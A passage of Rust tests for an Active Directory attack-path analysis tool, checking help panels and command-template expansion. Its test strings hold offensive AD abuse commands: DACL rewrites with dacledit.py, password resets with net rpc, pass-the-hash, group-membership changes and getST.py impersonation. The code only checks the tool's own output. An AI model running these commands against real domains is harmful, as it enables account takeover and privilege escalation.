            for tab in UiRelationshipHelpTab::ALL {
                assert!(
                    GENERATED_HELP_VARIANTS.iter().any(|variant| {
                        variant.relationship == *relationship && variant.tab == tab.key()
                    }),
                    "missing {} tab for {relationship}",
                    tab.label()
                );
            }

            let mut builder = GraphBuilder::new();
            let source = builder
                .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
                .unwrap();
            let target = builder
                .add_or_get_node(NodeDraft::new(NodeKind::User, "BOB@CORP.LOCAL"))
                .unwrap();
            let raw_kind_key = builder.intern("raw_kind").unwrap();
            let raw_kind_value = builder.intern(relationship).unwrap();
            let mut props = BTreeMap::new();
            props.insert(raw_kind_key, PropertyValue::String(raw_kind_value));
            let edge = builder
                .add_edge(
                    source,
                    target,
                    EdgeKind::from_right_name(relationship),
                    EdgeFlags::default(),
                    props,
                )
                .unwrap();
            let graph = builder.finish().unwrap();
            let state = UiState::new();
            let row = ui_edge_lines(&graph, &state, &[edge]).remove(0);
            assert!(row.spans.iter().any(|span| {
                matches!(span.action, UiClickAction::SelectEdge(id) if id == edge)
            }));

            let mut state = UiState::new();
            state.terminal_width = 1_000;
            state.selected_edge = Some(edge);
            for tab in UiRelationshipHelpTab::ALL {
                state.relationship_help_tab = tab;
                let panel = ui_right_panel(&graph, &state);
                let text = panel.join(" ");
                assert!(text.contains(tab.label()));
                assert!(
                    panel.len() > 10,
                    "empty {} tab for {relationship}",
                    tab.label()
                );
                assert!(
                    !text.contains("No abuse information available for this relationship"),
                    "generic fallback shown for {relationship} {}",
                    tab.label()
                );
                assert!(
                    !text.contains("No abuse information available for this node type"),
                    "node-type fallback shown for {relationship} {}",
                    tab.label()
                );
                assert!(
                    !text.contains("{{"),
                    "unexpanded template marker in {relationship} {}",
                    tab.label()
                );
            }
        }
    }

    #[test]
    fn member_of_local_group_reuses_member_of_help_sections() {
        let mut builder = GraphBuilder::new();
        let user = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
            .unwrap();
        let group = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Group, "REMOTE DESKTOP USERS"))
            .unwrap();
        let member_of = builder
            .add_edge(
                user,
                group,
                EdgeKind::MemberOf,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let member_of_local_group = builder
            .add_edge(
                user,
                group,
                EdgeKind::MemberOfLocalGroup,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();

        for tab in UiRelationshipHelpTab::ALL {
            let member_of_lines = ui_generated_relationship_help_lines(
                &graph,
                graph.edge(member_of).unwrap(),
                "MemberOf",
                tab,
                1_000,
            );
            let local_group_lines = ui_generated_relationship_help_lines(
                &graph,
                graph.edge(member_of_local_group).unwrap(),
                "MemberOfLocalGroup",
                tab,
                1_000,
            );
            assert_eq!(local_group_lines, member_of_lines, "{} tab", tab.label());
        }
    }

    #[test]
    fn write_dacl_user_abuse_uses_connected_node_names() {
        let mut builder = GraphBuilder::new();
        let source = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Group, "HELPDESK@CORP.LOCAL"))
            .unwrap();
        let target = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "BOB@CORP.LOCAL"))
            .unwrap();
        let edge = builder
            .add_edge(
                source,
                target,
                EdgeKind::WriteDacl,
                abh_schema::EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let mut state = UiState::new();
        state.terminal_width = 1_000;
        state.selected_edge = Some(edge);
        state.relationship_help_tab = UiRelationshipHelpTab::WindowsAbuse;

        let panel = ui_right_panel(&graph, &state)
            .join(" ")
            .split_whitespace()
            .collect::<Vec<_>>()
            .join(" ");

        assert!(panel.contains("ABUSE INFORMATION"));
        assert!(panel.contains("Source: [Group] HELPDESK@CORP.LOCAL"));
        assert!(panel.contains("Target: [User] BOB@CORP.LOCAL"));
        assert!(panel.contains("GenericAll also grants HELPDESK@CORP.LOCAL the permission to write to the \"msds-KeyCredentialLink\" attribute of BOB@CORP.LOCAL"));
        assert!(panel.contains("Shadow Credentials attack"));
        assert!(panel.contains("Set-DomainUserPassword -Identity 'BOB@CORP.LOCAL'"));
    }

    #[test]
    fn write_dacl_abuse_branches_on_group_and_laps_computer_targets() {
        let mut builder = GraphBuilder::new();
        let source = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
            .unwrap();
        let group = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Group, "ADMINS@CORP.LOCAL"))
            .unwrap();
        let mut computer_draft = NodeDraft::new(NodeKind::Computer, "WS01.CORP.LOCAL");
        computer_draft.flags.set(NodeFlags::LAPS, true);
        let computer = builder.add_or_get_node(computer_draft).unwrap();
        let group_edge = builder
            .add_edge(
                source,
                group,
                EdgeKind::WriteDacl,
                abh_schema::EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let computer_edge = builder
            .add_edge(
                source,
                computer,
                EdgeKind::WriteDacl,
                abh_schema::EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let mut state = UiState::new();
        state.terminal_width = 1_000;
        state.relationship_help_tab = UiRelationshipHelpTab::WindowsAbuse;

        state.selected_edge = Some(group_edge);
        let group_panel = ui_right_panel(&graph, &state).join(" ");
        assert!(group_panel.contains("grant yourself the AddMember permission"));
        assert!(group_panel.contains("-Rights WriteMembers"));
        assert!(!group_panel.contains("Retrieve LAPS Password"));

        state.selected_edge = Some(computer_edge);
        let computer_panel = ui_right_panel(&graph, &state).join(" ");
        assert!(computer_panel.contains("Retrieve LAPS Password"));
        assert!(computer_panel.contains("WS01.CORP.LOCAL"));
        assert!(computer_panel.contains("Resource-Based Constrained Delegation attack"));
    }

    #[test]
    fn write_dacl_help_buttons_precede_default_general_content() {
        let mut builder = GraphBuilder::new();
        let source = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Group, "HELPDESK@CORP.LOCAL"))
            .unwrap();
        let target = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "BOB@CORP.LOCAL"))
            .unwrap();
        let edge = builder
            .add_edge(
                source,
                target,
                EdgeKind::WriteDacl,
                abh_schema::EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let mut state = UiState::new();
        state.terminal_width = 1_000;
        state.selected_edge = Some(edge);

        let panel = ui_right_panel(&graph, &state);

        assert_eq!(
            &panel[..6],
            [
                "ABUSE INFORMATION",
                "[GENERAL]",
                "[🐧LINUX ABUSE]",
                "[🪟WINDOWS ABUSE]",
                "[OPSEC]",
                "[REFERENCES]",
            ]
        );
        let text = panel.join(" ");
        assert!(text.contains("The members of the group HELPDESK@CORP.LOCAL have"));
        assert!(text.contains("DACL (Discretionary Access Control List)"));
        assert!(!text.contains("dacledit.py"));
    }

    #[test]
    fn write_dacl_help_tabs_show_upstream_section_content() {
        let mut builder = GraphBuilder::new();
        let source = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
            .unwrap();
        let target = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "BOB@CORP.LOCAL"))
            .unwrap();
        let edge = builder
            .add_edge(
                source,
                target,
                EdgeKind::WriteDacl,
                abh_schema::EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let mut state = UiState::new();
        state.terminal_width = 1_000;
        state.selected_edge = Some(edge);

        let expected = [
            (UiRelationshipHelpTab::LinuxAbuse, "Impacket's dacledit"),
            (UiRelationshipHelpTab::WindowsAbuse, "Add-DomainObjectAcl"),
            (UiRelationshipHelpTab::Opsec, "4670 and 4662 events"),
            (
                UiRelationshipHelpTab::References,
                "https://github.com/CravateRouge/bloodyAD",
            ),
        ];
        for (tab, needle) in expected {
            state.relationship_help_tab = tab;
            let text = ui_right_panel(&graph, &state).join(" ");
            assert!(
                text.contains(needle),
                "{} content missing {needle}",
                tab.label()
            );
        }
    }

    #[test]
    fn write_dacl_help_button_click_switches_tab_without_clearing_edge() {
        let mut builder = GraphBuilder::new();
        let source = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
            .unwrap();
        let target = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "BOB@CORP.LOCAL"))
            .unwrap();
        let edge = builder
            .add_edge(
                source,
                target,
                EdgeKind::WriteDacl,
                abh_schema::EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let mut graph = builder.finish().unwrap();
        let mut state = UiState::new();
        state.selected_edge = Some(edge);
        state.hitboxes.push(ui_hitbox(
            1,
            20,
            1,
            1,
            UiClickAction::SelectRelationshipHelpTab(UiRelationshipHelpTab::LinuxAbuse),
            "[🐧LINUX ABUSE]",
        ));

        handle_ui_click(&mut graph, &PathBuf::from("unused-cache"), &mut state, 2, 1).unwrap();

        assert_eq!(
            state.relationship_help_tab,
            UiRelationshipHelpTab::LinuxAbuse
        );
        assert_eq!(state.selected_edge, Some(edge));
        assert_eq!(state.right_offset, 0);
    }

    #[test]
    fn filled_path_field_click_opens_resolved_node() {
        let mut builder = GraphBuilder::new();
        let user = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
            .unwrap();
        let mut graph = builder.finish().unwrap();
        let mut state = UiState::new();
        state.path_from = "ALICE@CORP.LOCAL".to_owned();
        state.path_from_cursor = ui_char_count(&state.path_from);
        state.hitboxes.push(ui_hitbox(
            1,
            40,
            1,
            1,
            UiClickAction::OpenInputFieldNode(UiFocus::PathFrom),
            "from: ALICE@CORP.LOCAL [X]",
        ));

        handle_ui_click(&mut graph, &PathBuf::from("unused-cache"), &mut state, 2, 1).unwrap();

        assert_eq!(state.selected, Some(user));
        assert_eq!(state.focus, Some(UiFocus::PathFrom));
        assert_eq!(state.center_title, "Selected ALICE@CORP.LOCAL");
    }

    #[test]
    fn filled_search_field_click_opens_resolved_node() {
        let mut builder = GraphBuilder::new();
        let user = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
            .unwrap();
        let mut graph = builder.finish().unwrap();
        let mut state = UiState::new();
        state.search = "ALICE@CORP.LOCAL".to_owned();
        state.search_cursor = ui_char_count(&state.search);
        state.hitboxes.push(ui_hitbox(
            1,
            40,
            1,
            1,
            UiClickAction::OpenInputFieldNode(UiFocus::Search),
            "term: ALICE@CORP.LOCAL [X]",
        ));

        handle_ui_click(&mut graph, &PathBuf::from("unused-cache"), &mut state, 2, 1).unwrap();

        assert_eq!(state.selected, Some(user));
        assert_eq!(state.focus, Some(UiFocus::Search));
        assert_eq!(state.center_title, "Selected ALICE@CORP.LOCAL");
    }

    #[test]
    fn write_dacl_linux_commands_fill_known_source_domain_and_account() {
        let mut builder = GraphBuilder::new();
        let source = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ANGEL@INLANEFREIGHT.LOCAL"))
            .unwrap();
        let target = builder
            .add_or_get_node(NodeDraft::new(NodeKind::GPO, "TESTGPO@INLANEFREIGHT.LOCAL"))
            .unwrap();
        let edge = builder
            .add_edge(
                source,
                target,
                EdgeKind::WriteDacl,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let mut state = UiState::new();
        state.terminal_width = 1_000;
        state.selected_edge = Some(edge);
        state.relationship_help_tab = UiRelationshipHelpTab::LinuxAbuse;

        let panel = ui_right_panel(&graph, &state).join("\n");

        assert!(panel.contains(
            "dacledit.py -action 'write' -rights 'FullControl' -principal 'ANGEL' -target 'TESTGPO' 'INLANEFREIGHT.LOCAL'/'ANGEL':'PASSWORD'"
        ), "{panel}");
        assert!(!panel.contains("'domain'/'controlledUser':'password'"));
    }

    #[test]
    fn ingest_accepts_multiple_positional_and_comma_delimited_inputs() {
        let cli = Cli::try_parse_from([
            "abh",
            "ingest",
            "first.zip,second.zip",
            "third.zip",
            "--append",
            "--output",
            "combined.bhx",
        ])
        .unwrap();

        let Commands::Ingest {
            inputs,
            output,
            append,
            ..
        } = cli.command.unwrap()
        else {
            panic!("ingest command should parse");
        };
        assert_eq!(
            inputs,
            vec![
                PathBuf::from("first.zip"),
                PathBuf::from("second.zip"),
                PathBuf::from("third.zip"),
            ]
        );
        assert_eq!(output, Some(PathBuf::from("combined.bhx")));
        assert!(append);
    }

    #[test]
    fn readme_command_examples_parse() {
        let examples: &[&[&str]] = &[
            &["abh", "ingest", "20260725153725_bloodhound.zip"],
            &["abh", "doctor"],
            &["abh", "stats", "--by-kind", "--by-edge-kind"],
            &["abh", "search", "alice"],
            &[
                "abh",
                "path",
                "--from",
                "ALICE@CORP.LOCAL",
                "--to",
                "tier0",
            ],
            &["abh", "owned-to-tier0"],
            &["abh", "dangerous-acls", "--format", "markdown"],
            &["abh", "ui"],
            &["abh", "ingest", "./bloodhound-json"],
            &[
                "abh",
                "ingest",
                "first.zip",
                "second.zip",
                "--progress",
            ],
            &["abh", "ingest", "latest.zip", "--append"],
            &["abh", "ingest", "latest.zip", "--force"],
            &[
                "abh",
                "query",
                "nodes(kind=User, enabled=true, hasspn=true, limit=25)",
            ],
            &[
                "abh",
                "query",
                "nodes(kind=Computer, domaincontroller=true)",
            ],
            &[
                "abh",
                "query",
                "nodes(kind in [User,Computer], owned=true)",
            ],
            &[
                "abh",
                "query",
                "nodes(kind=User, description~=\"service account\")",
            ],
            &["abh", "query", "nodes(kind=User, logoncount>=10)"],
            &[
                "abh",
                "query",
                "edges(kind in [GenericAll, WriteDacl, WriteOwner], limit=50)",
            ],
            &[
                "abh",
                "query",
                "edges(kind=MemberOf, from=\"ALICE@CORP.LOCAL\")",
            ],
            &[
                "abh",
                "query",
                "path(from=owned(), to=tier0(), edges=attack, max_depth=8, limit=10)",
            ],
            &[
                "abh",
                "query",
                "--format",
                "table",
                "MATCH (u:User) WHERE u.enabled = true RETURN u LIMIT 25",
            ],
            &[
                "abh",
                "query",
                "--format",
                "table",
                "MATCH (c:Computer) WHERE c.smbsigning = false RETURN c LIMIT 100",
            ],
            &[
                "abh",
                "query",
                "--format",
                "table",
                "MATCH (u:User) WHERE u.enabled = true AND (u.hasspn = true OR u.dontreqpreauth = true) RETURN u LIMIT 50",
            ],
            &[
                "abh",
                "query",
                "--format",
                "table",
                "MATCH (u:User) WHERE u.description IS NOT NULL RETURN u.name, u.description",
            ],
            &[
                "abh",
                "query",
                "--format",
                "table",
                "MATCH (u:User)-[r:MemberOf]->(g:Group) WHERE g.name CONTAINS \"DOMAIN ADMINS\" RETURN r",
            ],
            &[
                "abh",
                "query",
                "--format",
                "table",
                "MATCH p=shortestPath((u:User)-[*1..5]->(g:Group)) WHERE u.name CONTAINS \"ALICE\" AND g.name CONTAINS \"DOMAIN ADMINS\" RETURN p LIMIT 5",
            ],
            &[
                "abh",
                "query",
                "--format",
                "table",
                "MATCH p=(g:Group)-[r:Owns|WriteDacl|GenericAll]->(c:Computer) WHERE g.name STARTS WITH \"DOMAIN ADMINS\" RETURN p",
            ],
            &[
                "abh",
                "owned-to-tier0",
                "--format",
                "json",
                "-o",
                "paths.json",
            ],
            &[
                "abh",
                "dangerous-acls",
                "--format",
                "csv",
                "-o",
                "dangerous-acls.csv",
            ],
            &[
                "abh",
                "cert-esc",
                "--format",
                "markdown",
                "-o",
                "cert-report.md",
            ],
            &[
                "abh",
                "report",
                "-o",
                "assessment.md",
                "--redact",
                "names",
            ],
            &["abh", "blood", "-o", "blood-report.txt"],
            &[
                "abh",
                "diff",
                "old.bhx",
                "new.bhx",
                "--format",
                "markdown",
                "--redact",
                "names",
            ],
            &[
                "abh",
                "export",
                "--nodes",
                "--edges",
                "--format",
                "graphml",
                "-o",
                "graph.graphml",
            ],
            &[
                "abh",
                "export",
                "--format",
                "opengraph",
                "-o",
                "graph.json",
            ],
        ];

        for example in examples {
            Cli::try_parse_from(example.iter().copied()).unwrap_or_else(|error| {
                panic!("README example failed to parse: {example:?}: {error}")
            });
        }
    }

    #[test]
    fn documented_analysis_outputs_accept_output_paths() {
        for example in [
            [
                "abh",
                "owned-to-tier0",
                "--format",
                "json",
                "-o",
                "paths.json",
            ],
            [
                "abh",
                "dangerous-acls",
                "--format",
                "csv",
                "-o",
                "dangerous-acls.csv",
            ],
            [
                "abh",
                "cert-esc",
                "--format",
                "markdown",
                "-o",
                "cert-report.md",
            ],
        ] {
            Cli::try_parse_from(example).unwrap();
        }
    }

    #[test]
    fn default_cache_is_scoped_to_the_user_home() {
        assert_eq!(
            default_cache_for_home(Path::new("/home/example")),
            PathBuf::from("/home/example").join(".abh").join("cache")
        );
        assert_eq!(
            custom_queries_config_for_home(Path::new("/home/example")),
            PathBuf::from("/home/example")
                .join(".abh")
                .join("custom_queries.json")
        );
    }

    #[test]
    fn existing_cache_prompt_supports_append_rewrite_and_safe_quit() {
        for (answer, expected) in [
            ("a\n", IngestCacheAction::Append),
            ("append\n", IngestCacheAction::Append),
            ("r\n", IngestCacheAction::Rewrite),
            ("overwrite\n", IngestCacheAction::Rewrite),
            ("q\n", IngestCacheAction::Quit),
            ("\n", IngestCacheAction::Quit),
            ("", IngestCacheAction::Quit),
        ] {
            let mut reader = io::Cursor::new(answer.as_bytes());
            let mut output = Vec::new();
            let action =
                prompt_ingest_cache_action(&mut reader, &mut output, Path::new("cache.bhx"))
                    .unwrap();
            assert_eq!(action, expected);
            assert!(String::from_utf8(output)
                .unwrap()
                .contains("Quit without changes"));
        }

        let mut reader = io::Cursor::new(b"invalid\nappend\n");
        let mut output = Vec::new();
        assert_eq!(
            prompt_ingest_cache_action(&mut reader, &mut output, Path::new("cache.bhx")).unwrap(),
            IngestCacheAction::Append
        );
        assert!(String::from_utf8(output)
            .unwrap()
            .contains("Invalid choice"));
    }

    #[test]
    fn explicit_ingest_cache_actions_remain_non_interactive() {
        let path = std::env::temp_dir().join(format!(
            "abh-ingest-cache-action-test-{}",
            std::process::id()
        ));
        let _ = fs::remove_dir_all(&path);

        assert_eq!(
            resolve_ingest_cache_action(&path, false, false).unwrap(),
            IngestCacheAction::Create
        );
        assert!(resolve_ingest_cache_action(&path, true, false).is_err());
        assert_eq!(
            resolve_ingest_cache_action(&path, false, true).unwrap(),
            IngestCacheAction::Rewrite
        );

        fs::create_dir_all(&path).unwrap();
        assert_eq!(
            resolve_ingest_cache_action(&path, true, false).unwrap(),
            IngestCacheAction::Append
        );
        assert_eq!(
            resolve_ingest_cache_action(&path, false, true).unwrap(),
            IngestCacheAction::Rewrite
        );
        assert!(resolve_ingest_cache_action(&path, true, true).is_err());
        assert!(resolve_ingest_cache_action(&path, false, false).is_err());
        fs::remove_dir_all(path).unwrap();
    }

    #[test]
    fn ingest_source_files_preserves_each_input_in_multi_archive_history() {
        let inputs = vec![PathBuf::from("first.zip"), PathBuf::from("second.zip")];
        assert_eq!(
            ingest_source_files(&inputs, Some("CORP")),
            vec!["CORP: first.zip", "CORP: second.zip"]
        );
        assert_eq!(
            ingest_source_files(&[PathBuf::from("only.zip")], Some("CORP")),
            vec!["CORP"]
        );
    }

    #[test]
    fn every_custom_write_dacl_command_branch_expands_known_placeholders() {
        let targets = [
            (NodeKind::Group, "ADMINS@CORP.LOCAL"),
            (NodeKind::User, "BOB@CORP.LOCAL"),
            (NodeKind::Computer, "WS01.CORP.LOCAL"),
            (NodeKind::Domain, "CORP.LOCAL"),
            (NodeKind::GPO, "TESTGPO@CORP.LOCAL"),
            (NodeKind::OU, "IT@CORP.LOCAL"),
            (NodeKind::Container, "USERS@CORP.LOCAL"),
        ];
        for (kind, name) in targets {
            let mut builder = GraphBuilder::new();
            let source = builder
                .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
                .unwrap();
            let target = builder.add_or_get_node(NodeDraft::new(kind, name)).unwrap();
            let edge = builder
                .add_edge(
                    source,
                    target,
                    EdgeKind::WriteDacl,
                    EdgeFlags::default(),
                    BTreeMap::new(),
                )
                .unwrap();
            let graph = builder.finish().unwrap();
            let mut state = UiState::new();
            state.terminal_width = 1_000;
            state.selected_edge = Some(edge);
            for tab in [
                UiRelationshipHelpTab::LinuxAbuse,
                UiRelationshipHelpTab::WindowsAbuse,
            ] {
                state.relationship_help_tab = tab;
                let code = ui_right_panel(&graph, &state)
                    .into_iter()
                    .filter(|line| line.starts_with("  "))
                    .collect::<Vec<_>>()
                    .join("\n");
                for stale in [
                    "controlledUser",
                    "ControlledUser",
                    "TargetUser",
                    "TargetGroup",
                    "Password123!",
                    "newP@ssword2022",
                    "'domain'",
                    "'password'",
                ] {
                    assert!(
                        !code.contains(stale),
                        "stale {stale:?} for {kind} {}: {code}",
                        tab.label(),
                    );
                }
            }
        }
    }

    #[test]
    fn abuse_command_context_prefers_properties_and_resolves_unique_infrastructure() {
        let mut builder = GraphBuilder::new();
        let sam_key = builder.intern("samaccountname").unwrap();
        let sam_value = builder.intern("svc_override").unwrap();
        let dns_key = builder.intern("dnshostname").unwrap();
        let target_dns = builder.intern("WS01.CORP.LOCAL").unwrap();
        let dc_dns = builder.intern("DC01.CORP.LOCAL").unwrap();
        let ip_key = builder.intern("ipaddress").unwrap();
        let target_ip = builder.intern("10.10.10.25").unwrap();
        let dc_ip = builder.intern("10.10.10.10").unwrap();

        let mut source_draft = NodeDraft::new(NodeKind::User, "ALIAS@CORP.LOCAL");
        source_draft.sid = Some("S-1-5-21-1-1105".to_owned());
        source_draft.distinguished_name = Some("CN=Alias,DC=CORP,DC=LOCAL".to_owned());
        source_draft
            .props
            .insert(sam_key, PropertyValue::String(sam_value));
        let source = builder.add_or_get_node(source_draft).unwrap();

        let mut target_draft = NodeDraft::new(NodeKind::Computer, "WS-ALIAS@CORP.LOCAL");
        target_draft
            .props
            .insert(dns_key, PropertyValue::String(target_dns));
        target_draft
            .props
            .insert(ip_key, PropertyValue::String(target_ip));
        let target = builder.add_or_get_node(target_draft).unwrap();

        let mut dc_draft = NodeDraft::new(NodeKind::Computer, "DC-ALIAS@CORP.LOCAL");
        dc_draft.flags.set(NodeFlags::DOMAIN_CONTROLLER, true);
        dc_draft
            .props
            .insert(dns_key, PropertyValue::String(dc_dns));
        dc_draft.props.insert(ip_key, PropertyValue::String(dc_ip));
        builder.add_or_get_node(dc_draft).unwrap();

        let mut domain_draft = NodeDraft::new(NodeKind::Domain, "CORP.LOCAL");
        domain_draft.distinguished_name = Some("DC=CORP,DC=LOCAL".to_owned());
        builder.add_or_get_node(domain_draft).unwrap();

        let edge = builder
            .add_edge(
                source,
                target,
                EdgeKind::GenericAll,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let context = UiAbuseCommandContext::from_edge(&graph, graph.edge(edge).unwrap());

        assert_eq!(context.source_account.as_deref(), Some("svc_override"));
        assert_eq!(
            context.source_dn.as_deref(),
            Some("CN=Alias,DC=CORP,DC=LOCAL")
        );
        assert_eq!(context.domain_dn.as_deref(), Some("DC=CORP,DC=LOCAL"));
        assert_eq!(context.target_host.as_deref(), Some("WS01.CORP.LOCAL"));
        assert_eq!(context.target_ip.as_deref(), Some("10.10.10.25"));
        assert_eq!(context.dc_host.as_deref(), Some("DC01.CORP.LOCAL"));
        assert_eq!(context.dc_ip.as_deref(), Some("10.10.10.10"));
    }

    #[test]
    fn abuse_commands_keep_group_credentials_and_ambiguous_dcs_explicit() {
        let mut builder = GraphBuilder::new();
        let source = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Group, "HELPDESK@CORP.LOCAL"))
            .unwrap();
        let target = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "BOB@CORP.LOCAL"))
            .unwrap();
        for name in ["DC01.CORP.LOCAL", "DC02.CORP.LOCAL"] {
            let mut dc = NodeDraft::new(NodeKind::Computer, name);
            dc.flags.set(NodeFlags::DOMAIN_CONTROLLER, true);
            builder.add_or_get_node(dc).unwrap();
        }
        let edge = builder
            .add_edge(
                source,
                target,
                EdgeKind::GenericAll,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let context = UiAbuseCommandContext::from_edge(&graph, graph.edge(edge).unwrap());
        let expanded = ui_expand_abuse_command(
            "net rpc password TargetUser newP@ssword2022 -U DOMAIN/ControlledUser%Password -S DomainController",
            &context,
        );

        assert!(expanded.contains("BOB NEW_PASSWORD"));
        assert!(
            expanded.contains("CORP.LOCAL/CONTROLLED_USER%PASSWORD"),
            "{expanded}"
        );
        assert!(expanded.contains("-S DOMAIN_CONTROLLER"));
        assert!(expanded.starts_with("net rpc password "));
        assert!(!expanded.contains('<'));
        let pass_the_hash = ui_expand_abuse_command(
            "pth-net rpc password TargetUser newP@ssword2022 -U DOMAIN/ControlledUser%LMhash:NThash -S DomainController",
            &context,
        );
        assert!(pass_the_hash.starts_with("pth-net rpc password "));
        assert!(pass_the_hash.contains("CONTROLLED_USER%LM_HASH:NT_HASH"));
        assert!(!pass_the_hash.contains('<'));
        assert!(context.dc_host.is_none());
    }

    #[test]
    fn write_dacl_linux_samba_commands_use_account_names() {
        let mut builder = GraphBuilder::new();
        let source = builder
            .add_or_get_node(NodeDraft::new(
                NodeKind::User,
                "MBERNARD@SERVICECENTER.EVERGREENHEALTH.AD",
            ))
            .unwrap();
        let target = builder
            .add_or_get_node(NodeDraft::new(
                NodeKind::User,
                "SLEE@SERVICECENTER.EVERGREENHEALTH.AD",
            ))
            .unwrap();
        let edge = builder
            .add_edge(
                source,
                target,
                EdgeKind::WriteDacl,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let output =
            ui_write_dacl_linux_abuse_lines(&graph, graph.edge(edge).unwrap(), 200).join("\n");

        assert!(output.contains("-principal 'MBERNARD' -target 'SLEE'"));
        assert!(output.contains("net rpc password \"SLEE\""));
        assert!(output.contains("pth-net rpc password \"SLEE\""));
        assert!(output.contains("--request-user 'SLEE@SERVICECENTER.EVERGREENHEALTH.AD'"));
    }

    #[test]
    fn group_membership_commands_use_a_member_role_not_the_target_group() {
        let mut builder = GraphBuilder::new();
        let source = builder
            .add_or_get_node(NodeDraft::new(
                NodeKind::Group,
                "SVC_ADMINS@INLANEFREIGHT.AD",
            ))
            .unwrap();
        let target = builder
            .add_or_get_node(NodeDraft::new(
                NodeKind::Group,
                "Administrators@INLANEFREIGHT.AD",
            ))
            .unwrap();
        let mut dc = NodeDraft::new(NodeKind::Computer, "DC.INLANEFREIGHT.AD");
        dc.flags.set(NodeFlags::DOMAIN_CONTROLLER, true);
        builder.add_or_get_node(dc).unwrap();
        let edge = builder
            .add_edge(
                source,
                target,
                EdgeKind::GenericAll,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let context = UiAbuseCommandContext::from_edge(&graph, graph.edge(edge).unwrap());

        let net = ui_expand_abuse_command(
            "net rpc group addmem \"TargetGroup\" \"TargetUser\" -U \"DOMAIN\"/\"ControlledUser\"%\"Password\" -S \"DomainController\"",
            &context,
        );
        let powerview = ui_expand_abuse_command(
            "Add-DomainGroupMember -Identity 'Domain Admins' -Members 'harmj0y' -Credential $Cred",
            &context,
        );
        let owner = ui_expand_abuse_command(
            "Set-DomainObjectOwner -Credential $Cred -TargetIdentity \"Domain Admins\" -OwnerIdentity harmj0y",
            &context,
        );

        assert!(net.contains("addmem \"Administrators\" \"USER\""));
        assert!(!net.contains("\"Administrators\" \"Administrators\""));
        assert!(powerview.contains("-Identity 'Administrators' -Members 'USER'"));
        assert!(owner.contains("-TargetIdentity \"Administrators\" -OwnerIdentity OWNER_PRINCIPAL"));
    }

    #[test]
    fn group_membership_commands_add_the_source_user_when_it_is_known() {
        let mut builder = GraphBuilder::new();
        let source = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
            .unwrap();
        let target = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Group, "ADMINS@CORP.LOCAL"))
            .unwrap();
        let edge = builder
            .add_edge(
                source,
                target,
                EdgeKind::AddMember,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let context = UiAbuseCommandContext::from_edge(&graph, graph.edge(edge).unwrap());
        let expanded = ui_expand_abuse_command(
            "net rpc group addmem \"TargetGroup\" \"TargetUser\" -U \"DOMAIN\"/\"ControlledUser\"%\"Password\" -S \"DomainController\"",
            &context,
        );

        assert!(expanded.contains("addmem \"ADMINS\" \"ALICE\""));
    }

    #[test]
    fn constrained_delegation_uses_the_source_account_as_victim() {
        let mut builder = GraphBuilder::new();
        let source = builder
            .add_or_get_node(NodeDraft::new(
                NodeKind::Computer,
                "WS02.MGMT.EVERGREENHEALTH.SYS",
            ))
            .unwrap();
        let target = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Computer, "MGMT01"))
            .unwrap();
        let edge = builder
            .add_edge(
                source,
                target,
                EdgeKind::AllowedToDelegate,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let context = UiAbuseCommandContext::from_edge_with_relationship(
            &graph,
            graph.edge(edge).unwrap(),
            Some("AllowedToDelegate"),
        );

        let impacket = ui_expand_abuse_command(
            "getST.py -spn 'HTTP/PRIMARY.testlab.local' -impersonate 'admin' -altservice 'cifs' -hashes :2b576acbe6bcfda7294d6bd18041b8fe 'domain/victim'",
            &context,
        );
        let rubeus = ui_expand_abuse_command(
